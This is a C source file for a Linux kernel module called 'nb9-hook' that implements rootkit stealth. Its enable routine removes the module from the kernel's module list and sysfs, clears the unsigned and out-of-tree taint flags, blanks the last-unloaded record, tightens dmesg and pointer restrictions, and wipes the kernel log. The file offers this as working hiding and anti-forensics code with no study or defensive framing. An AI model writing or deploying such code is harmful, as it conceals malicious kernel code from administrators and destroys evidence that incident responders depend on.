/*
 * SPDX-License-Identifier: MIT
 * License: MIT
 *
 * nb9-hook
 * Author: mahdi bin iqbal <islamdmahadi943@gmail.com>
 * Copyright (c) 2026 mahdi bin iqbal <islamdmahadi943@gmail.com>
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/sysfs.h>
#include <linux/slab.h>
#include <linux/mutex.h>
#include <linux/bitops.h>
#include <linux/rcupdate.h>
#include <linux/syslog.h>
#include <linux/kallsyms.h>

#include "nb9.h"

extern struct list_head modules;
extern struct mutex module_mutex;
extern unsigned long tainted_mask;
extern int dmesg_restrict;
extern int kptr_restrict;
extern char last_unloaded_module[];

#ifdef CONFIG_KALLSYMS
struct nb9_notes_attrs {
	struct kobject *dir;
	unsigned int notes;
	struct bin_attribute attrs[0];
};

struct nb9_sect_attr {
	struct bin_attribute battr;
	unsigned long address;
};

struct nb9_sect_attrs {
	struct attribute_group grp;
	unsigned int nsections;
	struct nb9_sect_attr attrs[0];
};
#endif

static bool nb9_stealth_on;
static bool nb9_unlinked;
static bool nb9_saved;
static bool nb9_sysfs_detached;
static int nb9_saved_dmesg_restrict;
static int nb9_saved_kptr_restrict;

bool nb9_stealth_is_enabled(void)
{
	return READ_ONCE(nb9_stealth_on);
}

static void nb9_stealth_save_sysctls(void)
{
	if (nb9_saved)
		return;
	nb9_saved_dmesg_restrict = READ_ONCE(dmesg_restrict);
	nb9_saved_kptr_restrict = READ_ONCE(kptr_restrict);
	nb9_saved = true;
}

static void nb9_stealth_restore_sysctls(void)
{
	if (!nb9_saved)
		return;
	WRITE_ONCE(dmesg_restrict, nb9_saved_dmesg_restrict);
	WRITE_ONCE(kptr_restrict, nb9_saved_kptr_restrict);
	nb9_saved = false;
}

static void nb9_sysfs_detach(struct module *mod)
{
	void (*remove_modinfo)(struct module *, int);
	struct kobject *kobj = &mod->mkobj.kobj;
	void *spare;

	if (READ_ONCE(nb9_sysfs_detached) || !kobj->state_in_sysfs)
		return;

#ifdef CONFIG_KALLSYMS
	{
		struct nb9_notes_attrs *na = (void *)mod->notes_attrs;

		if (na) {
			if (na->dir)
				kobject_put(na->dir);
			kfree(na);
			mod->notes_attrs = NULL;
		}
	}
	{
		struct nb9_sect_attrs *sa = (void *)mod->sect_attrs;
		unsigned int i;

		if (sa) {
			sysfs_remove_group(kobj, &sa->grp);
			for (i = 0; i < sa->nsections; i++)
				kfree(sa->attrs[i].battr.attr.name);
			kfree(sa);
			mod->sect_attrs = NULL;
		}
	}
#endif

	spare = kzalloc(32, GFP_KERNEL);
	remove_modinfo = (void *)kallsyms_lookup_name("module_remove_modinfo_attrs");
	if (spare && remove_modinfo) {
		remove_modinfo(mod, -1);
		mod->modinfo_attrs = spare;
	} else {
		kfree(spare);
	}

	kobject_put(mod->mkobj.drivers_dir);
	mod->mkobj.drivers_dir = NULL;
	kobject_put(mod->holders_dir);
	mod->holders_dir = NULL;

	kobject_del(kobj);
	WRITE_ONCE(nb9_sysfs_detached, true);
}

int nb9_stealth_enable(void)
{
	struct module *mod = THIS_MODULE;

	if (READ_ONCE(nb9_stealth_on))
		return 0;

	nb9_stealth_save_sysctls();

	WRITE_ONCE(nb9_stealth_on, true);

	if (mod) {
		mutex_lock(&module_mutex);
		if (!READ_ONCE(nb9_unlinked)) {
			list_del_rcu(&mod->list);
			WRITE_ONCE(nb9_unlinked, true);
		}
		mutex_unlock(&module_mutex);

		synchronize_rcu();

		nb9_sysfs_detach(mod);
	}

	clear_bit(TAINT_OOT_MODULE, &tainted_mask);
	clear_bit(TAINT_UNSIGNED_MODULE, &tainted_mask);

	last_unloaded_module[0] = '\0';

	WRITE_ONCE(dmesg_restrict, 1);
	WRITE_ONCE(kptr_restrict, 2);

	do_syslog(SYSLOG_ACTION_CLEAR, NULL, 0, SYSLOG_FROM_READER);

	return 0;
}

int nb9_stealth_disable(void)
{
	struct module *mod = THIS_MODULE;

	if (!READ_ONCE(nb9_stealth_on))
		return 0;

	WRITE_ONCE(nb9_stealth_on, false);

	if (mod && READ_ONCE(nb9_unlinked)) {
		mutex_lock(&module_mutex);
		list_add_tail_rcu(&mod->list, &modules);
		mutex_unlock(&module_mutex);
		WRITE_ONCE(nb9_unlinked, false);
	}

	nb9_stealth_restore_sysctls();
	return 0;
}
